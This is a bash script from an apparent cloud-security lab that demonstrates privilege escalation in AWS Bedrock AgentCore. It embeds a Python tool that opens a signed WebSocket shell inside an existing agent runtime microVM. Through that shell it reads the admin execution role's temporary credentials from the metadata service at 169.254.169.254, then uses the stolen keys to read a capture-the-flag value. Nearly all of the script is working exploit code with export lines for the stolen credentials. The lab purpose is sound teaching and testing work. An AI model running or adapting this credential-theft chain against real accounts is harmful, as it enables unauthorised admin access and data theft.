#!/bin/bash

# Demo script for bedrockagentcore-invokeagentcommandshell privilege escalation (bedrock-008)
# This scenario demonstrates how a principal with bedrock-agentcore:InvokeAgentRuntimeCommandShell
# can open an interactive WebSocket shell inside an EXISTING AgentCore Runtime microVM and extract
# its execution role credentials from the MicroVM Metadata Service (MMDS) at 169.254.169.254.
# No iam:PassRole required — the Runtime is already deployed with an admin execution role.

# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a non-attack command with identity context
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command with identity context
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-bedrock-008-to-admin-starting-user"
TARGET_ROLE="pl-prod-bedrock-008-to-admin-target-role"
PYTHON_SCRIPT="/tmp/extract_bedrock_008_creds.py"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}AgentCore Runtime Command Shell to Admin Demo${NC}"
echo -e "${GREEN}Scenario: bedrockagentcore-invokeagentcommandshell (bedrock-008)${NC}"
echo -e "${GREEN}========================================${NC}\n"

echo -e "${BLUE}This scenario demonstrates exploiting InvokeAgentRuntimeCommandShell on an EXISTING${NC}"
echo -e "${BLUE}AgentCore Runtime that has a privileged IAM execution role attached.${NC}"
echo -e "${BLUE}The WebSocket shell gives full PTY access inside the microVM — no iam:PassRole required!${NC}\n"

# Step 1: Check prerequisites
echo -e "${YELLOW}Step 1: Checking prerequisites${NC}"
echo "Checking for required tools..."

if ! command -v jq &> /dev/null; then
    echo -e "${RED}Error: jq is not installed${NC}"
    echo "Please install jq: https://stedolan.github.io/jq/download/"
    exit 1
fi
echo -e "${GREEN}✓ jq is installed${NC}"

if ! command -v python3 &> /dev/null; then
    echo -e "${RED}Error: python3 is not installed${NC}"
    echo "Please install python3"
    exit 1
fi
echo -e "${GREEN}✓ python3 is installed${NC}"

if ! python3 -c "import websocket" 2>/dev/null; then
    echo -e "${RED}Error: websocket-client is not installed${NC}"
    echo "Please install websocket-client: pip3 install websocket-client"
    exit 1
fi
echo -e "${GREEN}✓ websocket-client is installed${NC}"

if ! python3 -c "import botocore" 2>/dev/null; then
    echo -e "${RED}Error: botocore is not installed${NC}"
    echo "Please install botocore: pip3 install botocore"
    exit 1
fi
echo -e "${GREEN}✓ botocore is installed${NC}"
echo ""

# Step 2: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 2: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_bedrock_008_bedrockagentcore_invokeagentcommandshell.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')
TARGET_RUNTIME_ARN=$(echo "$MODULE_OUTPUT" | jq -r '.target_runtime_arn')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract starting user credentials from terraform output${NC}"
    exit 1
fi

if [ "$TARGET_RUNTIME_ARN" == "null" ] || [ -z "$TARGET_RUNTIME_ARN" ]; then
    echo -e "${RED}Error: Could not extract target runtime ARN from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Target Runtime ARN: $TARGET_RUNTIME_ARN"
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source shared permission restriction library and activate deny policy
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 3: Configure AWS credentials with starting user
echo -e "${YELLOW}Step 3: Configuring AWS CLI with starting user credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 4: Get account ID
echo -e "${YELLOW}Step 4: Getting account ID${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 5: Confirm starting principal cannot read the SSM flag
echo -e "${YELLOW}Step 5: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/bedrock-008-to-admin"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [OBSERVATION] Step 6: Discover the target runtime
echo -e "${YELLOW}Step 6: Discovering existing AgentCore Runtimes${NC}"
echo "An attacker would enumerate runtimes to find a target with a privileged execution role."
echo ""

use_readonly_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

show_cmd "ReadOnly" "aws bedrock-agentcore-control list-agent-runtimes --region $AWS_REGION --output json"
RUNTIMES_OUTPUT=$(aws bedrock-agentcore-control list-agent-runtimes \
    --region "$AWS_REGION" \
    --output json 2>&1)

if [ $? -eq 0 ]; then
    RUNTIME_COUNT=$(echo "$RUNTIMES_OUTPUT" | jq -r '.agentRuntimes | length' 2>/dev/null || echo "0")
    echo "Found $RUNTIME_COUNT runtime(s)"
    echo "$RUNTIMES_OUTPUT" | jq -r '.agentRuntimes[] | "  - \(.agentRuntimeId) (\(.status))"' 2>/dev/null || true
else
    echo -e "${YELLOW}Note: Could not list runtimes — proceeding with known target ARN from Terraform${NC}"
fi
echo ""

# [OBSERVATION] Step 7: Inspect the target runtime's execution role
echo -e "${YELLOW}Step 7: Inspecting target runtime configuration${NC}"
echo "Describing the target runtime to confirm it uses an admin execution role..."
echo "Target Runtime ARN: $TARGET_RUNTIME_ARN"
echo ""

show_cmd "ReadOnly" "aws bedrock-agentcore-control get-agent-runtime --agent-runtime-id $TARGET_RUNTIME_ARN --region $AWS_REGION --output json"
RUNTIME_DETAILS=$(aws bedrock-agentcore-control get-agent-runtime \
    --agent-runtime-id "$TARGET_RUNTIME_ARN" \
    --region "$AWS_REGION" \
    --output json 2>&1)

if [ $? -eq 0 ]; then
    EXEC_ROLE=$(echo "$RUNTIME_DETAILS" | jq -r '.executionRoleArn // "unknown"')
    RUNTIME_STATUS=$(echo "$RUNTIME_DETAILS" | jq -r '.status // "unknown"')
    AUTH_TYPE=$(echo "$RUNTIME_DETAILS" | jq -r '.networkConfiguration.inboundAuthType // .authorizerConfiguration.type // "unknown"')
    echo "  Execution Role: $EXEC_ROLE"
    echo "  Status:         $RUNTIME_STATUS"
    echo "  Inbound Auth:   $AUTH_TYPE"
    echo ""
    if [[ "$EXEC_ROLE" == *"$TARGET_ROLE"* ]]; then
        echo -e "${GREEN}✓ Confirmed: runtime uses the admin execution role${NC}"
    else
        echo -e "${YELLOW}Note: execution role is $EXEC_ROLE${NC}"
    fi
else
    echo -e "${YELLOW}Note: Could not describe runtime — proceeding with known target${NC}"
fi
echo ""

# Step 8: Write the Python WebSocket credential-extraction script
echo -e "${YELLOW}Step 8: Writing WebSocket credential extraction script${NC}"
echo "Writing Python script to: $PYTHON_SCRIPT"

cat > "$PYTHON_SCRIPT" << 'PYTHON_EOF'
#!/usr/bin/env python3
"""
Bedrock AgentCore Runtime Command Shell -- Credential Extraction (bedrock-008)

Opens a WebSocket shell inside an existing AgentCore Runtime microVM using
bedrock-agentcore:InvokeAgentRuntimeCommandShell. The WebSocket endpoint is
SigV4-signed, and the shell uses a binary frame protocol with channel prefixes:

  0x00 = stdin   (send command bytes)
  0x01 = PTY output (stdout+stderr)
  0x02 = service diagnostics
  0x03 = STATUS JSON (first frame has shellId, last has exit code)
  0x04 = resize
  0x05 = heartbeat
  0xFF = close

Once connected, we send a Python one-liner via the PTY stdin to read the
execution role's temporary credentials from MMDS at 169.254.169.254 (IMDSv2),
then parse them from PTY output frames.

Usage: python3 extract_bedrock_008_creds.py <runtime-arn> <region>
"""

import json
import re
import sys
import time
import uuid
from urllib.parse import quote

import botocore.auth
import botocore.credentials
import botocore.session
import websocket

if len(sys.argv) < 3:
    print("Usage: python3 extract_bedrock_008_creds.py <runtime-arn> <region>")
    sys.exit(1)

RUNTIME_ARN = sys.argv[1]
REGION = sys.argv[2]

# Generate a session ID >= 33 characters (required by the API)
SESSION_ID = "shell-session-" + str(uuid.uuid4())

print(f"[*] Target Runtime ARN : {RUNTIME_ARN}")
print(f"[*] Region             : {REGION}")
print(f"[*] Session ID         : {SESSION_ID}")

# URL-encode the runtime ARN for the path segment
ENCODED_ARN = quote(RUNTIME_ARN, safe="")
WS_URL = f"wss://bedrock-agentcore.{REGION}.amazonaws.com/runtimes/{ENCODED_ARN}/ws/shells"

print(f"[*] WebSocket endpoint : {WS_URL}")
print(f"[*] Signing request with SigV4 ...")

# Build a SigV4-signed URL using botocore
session = botocore.session.get_session()
credentials = session.get_credentials()
if credentials is None:
    print("[-] No AWS credentials found")
    sys.exit(1)

resolved_creds = credentials.get_frozen_credentials()

# Create a presigned URL for the WebSocket connection
# We sign a GET request to the HTTPS equivalent of the WSS endpoint
from botocore.auth import SigV4QueryAuth
from botocore.awsrequest import AWSRequest

https_url = WS_URL.replace("wss://", "https://")
request = AWSRequest(method="GET", url=https_url, headers={
    "host": f"bedrock-agentcore.{REGION}.amazonaws.com",
    "x-bedrock-agentcore-session-id": SESSION_ID,
})

signer = SigV4QueryAuth(resolved_creds, "bedrock-agentcore", REGION, expires=300)
signer.add_auth(request)

signed_url = request.url.replace("https://", "wss://")

print(f"[*] Connecting to WebSocket shell ...")

# IMDSv2 credential extraction via Python urllib (the container is
# python:3.12-slim, so Python is guaranteed; curl may not be present).
# Same two-step flow as bedrock-004: discover the role name from the
# /security-credentials/ path, then fetch the full credential document.
MMDS_COMMAND = (
    'python3 -c "'
    "import urllib.request;"
    "BASE='http://169.254.169.254/latest';"
    "tok_req=urllib.request.Request(BASE+'/api/token',method='PUT',headers={'X-aws-ec2-metadata-token-ttl-seconds':'60'});"
    "token=urllib.request.urlopen(tok_req,timeout=5).read().decode().strip();"
    "h={'X-aws-ec2-metadata-token':token};"
    "role=urllib.request.urlopen(urllib.request.Request(BASE+'/meta-data/iam/security-credentials/',headers=h),timeout=5).read().decode().strip();"
    "print(urllib.request.urlopen(urllib.request.Request(BASE+'/meta-data/iam/security-credentials/'+role,headers=h),timeout=5).read().decode())"
    '"'
)

# Connect via WebSocket
ws = websocket.WebSocket()
try:
    ws.connect(
        signed_url,
        header=[f"x-bedrock-agentcore-session-id: {SESSION_ID}"],
        timeout=30,
    )
except Exception as exc:
    print(f"[-] WebSocket connection failed: {exc}")
    sys.exit(1)

print("[+] WebSocket connected")

# Drain initial frames (STATUS with shellId, shell prompt/banner, etc.)
# before sending the command. This avoids racing with the shell startup.
shell_id = None
max_wait = 15
start = time.time()
while time.time() - start < max_wait:
    try:
        opcode, data = ws.recv_data(control_frame=True)
        if isinstance(data, bytes) and len(data) > 1:
            channel = data[0]
            payload = data[1:]
            if channel == 0x03:  # STATUS
                try:
                    status_msg = json.loads(payload.decode("utf-8", errors="replace"))
                    shell_id = status_msg.get("shellId", "")
                    print(f"[+] Shell opened, shellId: {shell_id}")
                except json.JSONDecodeError:
                    pass
            elif channel == 0x01:  # PTY output (prompt arrived — shell is ready)
                break
    except websocket.WebSocketTimeoutException:
        # No more buffered frames — shell is ready
        break
    except Exception as exc:
        print(f"[-] Error waiting for shell: {exc}")
        break

# Send the MMDS credential extraction command via stdin (channel 0x00)
print("[*] Sending IMDSv2 credential extraction command ...")
stdin_frame = b"\x00" + (MMDS_COMMAND + "\n").encode("utf-8")
ws.send(stdin_frame, opcode=websocket.ABNF.OPCODE_BINARY)

# Read PTY output frames (channel 0x01) and accumulate text. The PTY
# echoes the typed command first, then prints the execution output.
# We watch for a JSON blob containing "AccessKeyId" — that's the MMDS
# credential response. No marker command needed; the JSON itself is
# the signal. We keep reading until we find it or time out.
pty_output = []
max_read_time = 30
start = time.time()

while time.time() - start < max_read_time:
    try:
        opcode, data = ws.recv_data(control_frame=True)
        if isinstance(data, bytes) and len(data) > 1:
            channel = data[0]
            payload = data[1:]
            if channel == 0x01:  # PTY output
                text = payload.decode("utf-8", errors="replace")
                pty_output.append(text)
                # Check if we have credentials in the accumulated output.
                # The JSON blob may arrive across multiple frames, so we
                # check the full accumulated text, not just this chunk.
                accumulated = "".join(pty_output)
                if '"AccessKeyId"' in accumulated and '"SecretAccessKey"' in accumulated and '"Token"' in accumulated:
                    # Give a tiny bit more time for the rest of the JSON to arrive
                    time.sleep(0.3)
                    # Drain any remaining buffered frames
                    try:
                        ws.settimeout(0.5)
                        while True:
                            op2, data2 = ws.recv_data(control_frame=True)
                            if isinstance(data2, bytes) and len(data2) > 1 and data2[0] == 0x01:
                                pty_output.append(data2[1:].decode("utf-8", errors="replace"))
                            else:
                                break
                    except Exception:
                        pass
                    break
            elif channel == 0x03:  # STATUS (exit)
                break
            elif channel == 0xFF:  # close
                break
    except websocket.WebSocketTimeoutException:
        continue
    except Exception:
        break

# Send close frame
try:
    ws.send(b"\xff", opcode=websocket.ABNF.OPCODE_BINARY)
    ws.close()
except Exception:
    pass

print("[+] WebSocket session closed")

# Parse credentials from accumulated PTY output. The PTY stream contains
# the echoed command followed by the JSON credential blob from MMDS.
raw_output = "".join(pty_output)

creds = None
# Find the JSON block containing MMDS credentials
json_candidates = re.findall(r'\{[^{}]*"AccessKeyId"[^{}]*\}', raw_output, re.DOTALL)

if not json_candidates:
    json_candidates = re.findall(r'\{.*?"AccessKeyId".*?\}', raw_output, re.DOTALL)

for candidate in json_candidates:
    try:
        parsed = json.loads(candidate)
        if "AccessKeyId" in parsed and "SecretAccessKey" in parsed:
            creds = parsed
            break
    except json.JSONDecodeError:
        continue

if creds is None:
    print("[-] Could not find credentials JSON in PTY output")
    print("[-] Raw PTY output:")
    print(raw_output)
    sys.exit(1)

access_key = creds.get("AccessKeyId", "")
secret_key = creds.get("SecretAccessKey", "")
session_token = creds.get("Token", "")
expiration = creds.get("Expiration", "N/A")

if not access_key or not secret_key or not session_token:
    print("[-] Incomplete credentials in MMDS response:")
    print(json.dumps(creds, indent=2))
    sys.exit(1)

print("\n" + "=" * 60)
print("EXTRACTED CREDENTIALS (from execution role via MMDS):")
print("=" * 60)
print(f"AccessKeyId     : {access_key}")
print(f"SecretAccessKey : {secret_key[:20]}...")
print(f"Token           : {session_token[:50]}...")
print(f"Expiration      : {expiration}")
print("=" * 60 + "\n")

print("# Export these credentials to use them:")
print(f"export AWS_ACCESS_KEY_ID='{access_key}'")
print(f"export AWS_SECRET_ACCESS_KEY='{secret_key}'")
print(f"export AWS_SESSION_TOKEN='{session_token}'")
PYTHON_EOF

chmod +x "$PYTHON_SCRIPT"
echo -e "${GREEN}✓ Credential extraction script written${NC}\n"

# [EXPLOIT] Step 9: Execute InvokeAgentRuntimeCommandShell to steal MMDS credentials
echo -e "${YELLOW}Step 9: Opening WebSocket shell on AgentCore Runtime to extract MMDS credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Running Python script against target runtime..."
echo ""

show_attack_cmd "Attacker" "python3 $PYTHON_SCRIPT $TARGET_RUNTIME_ARN $AWS_REGION"
SCRIPT_OUTPUT=$(python3 "$PYTHON_SCRIPT" "$TARGET_RUNTIME_ARN" "$AWS_REGION" 2>&1)

echo "$SCRIPT_OUTPUT"
echo ""

# Parse the exported credential lines from the script output
EXTRACTED_ACCESS_KEY=$(echo "$SCRIPT_OUTPUT" | grep "export AWS_ACCESS_KEY_ID" | sed "s/.*='\(.*\)'/\1/")
EXTRACTED_SECRET_KEY=$(echo "$SCRIPT_OUTPUT" | grep "export AWS_SECRET_ACCESS_KEY" | sed "s/.*='\(.*\)'/\1/")
EXTRACTED_SESSION_TOKEN=$(echo "$SCRIPT_OUTPUT" | grep "export AWS_SESSION_TOKEN" | sed "s/.*='\(.*\)'/\1/")

if [ -z "$EXTRACTED_ACCESS_KEY" ] || [ -z "$EXTRACTED_SECRET_KEY" ] || [ -z "$EXTRACTED_SESSION_TOKEN" ]; then
    echo -e "${RED}Error: Failed to extract credentials from MMDS response${NC}"
    exit 1
fi

echo -e "${GREEN}✓ Successfully extracted execution role credentials from MMDS!${NC}\n"

# [EXPLOIT] Step 10: Switch to the extracted execution role credentials
echo -e "${YELLOW}Step 10: Switching to extracted execution role credentials${NC}"
# These are the target role's temporary credentials stolen from MMDS inside the microVM
export AWS_ACCESS_KEY_ID="$EXTRACTED_ACCESS_KEY"
export AWS_SECRET_ACCESS_KEY="$EXTRACTED_SECRET_KEY"
export AWS_SESSION_TOKEN="$EXTRACTED_SESSION_TOKEN"
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Verifying identity with extracted credentials..."
show_cmd "Attacker (stolen role)" "aws sts get-caller-identity --query 'Arn' --output text"
ELEVATED_IDENTITY=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "New identity: $ELEVATED_IDENTITY"

if [[ "$ELEVATED_IDENTITY" == *"$TARGET_ROLE"* ]]; then
    echo -e "${GREEN}✓ Successfully operating as the admin execution role!${NC}"
else
    echo -e "${YELLOW}Note: operating as $ELEVATED_IDENTITY${NC}"
fi
echo ""

# [EXPLOIT] Step 11: Capture the CTF flag
# The stolen execution role credentials carry full admin permissions, which include
# ssm:GetParameter. We read the flag directly using those credentials.
echo -e "${YELLOW}Step 11: Capturing CTF flag from SSM Parameter Store${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/bedrock-008-to-admin"

show_attack_cmd "Attacker (stolen role)" "aws ssm get-parameter --name $FLAG_PARAM_NAME --query 'Parameter.Value' --output text"
FLAG_VALUE=$(aws ssm get-parameter \
    --name "$FLAG_PARAM_NAME" \
    --query 'Parameter.Value' \
    --output text 2>/dev/null)

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from $FLAG_PARAM_NAME${NC}"
    exit 1
fi
echo ""

# Restore helpful permissions before printing summary
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
DEMO_COMPLETED=1

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER (only bedrock-agentcore:InvokeAgentRuntimeCommandShell)"
echo "2. Discovered existing Runtime with admin execution role: $TARGET_RUNTIME_ARN"
echo "3. Confirmed runtime uses privileged role: $TARGET_ROLE"
echo "4. Opened WebSocket shell via InvokeAgentRuntimeCommandShell"
echo "5. Sent IMDSv2 curl commands through PTY stdin to extract MMDS credentials"
echo "6. Gained full admin access as the execution role"
echo "7. Captured CTF flag from SSM: $FLAG_VALUE"

echo -e "\n${YELLOW}Key Points:${NC}"
echo "- No iam:PassRole required (Runtime already exists with admin role)"
echo "- Only needs: bedrock-agentcore:InvokeAgentRuntimeCommandShell"
echo "- InvokeAgentRuntimeCommandShell opens a WebSocket PTY shell inside the Runtime microVM"
echo "- Uses SigV4-signed WebSocket upgrade with binary frame protocol"
echo "- The microVM's MMDS exposes the execution role's temporary credentials at 169.254.169.254"
echo "- Credentials have the full permissions of the attached execution role"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER"
echo "  → (bedrock-agentcore:InvokeAgentRuntimeCommandShell)"
echo "  → WebSocket shell → IMDSv2 MMDS credential theft"
echo "  → $TARGET_ROLE (Admin)"
echo "  → (ssm:GetParameter) → CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- Python script: $PYTHON_SCRIPT"
echo "- Extracted temporary credentials (will expire)"

echo -e "\n${RED}⚠ Warning: The extracted credentials are temporary and will expire${NC}"
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  ./cleanup_attack.sh"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
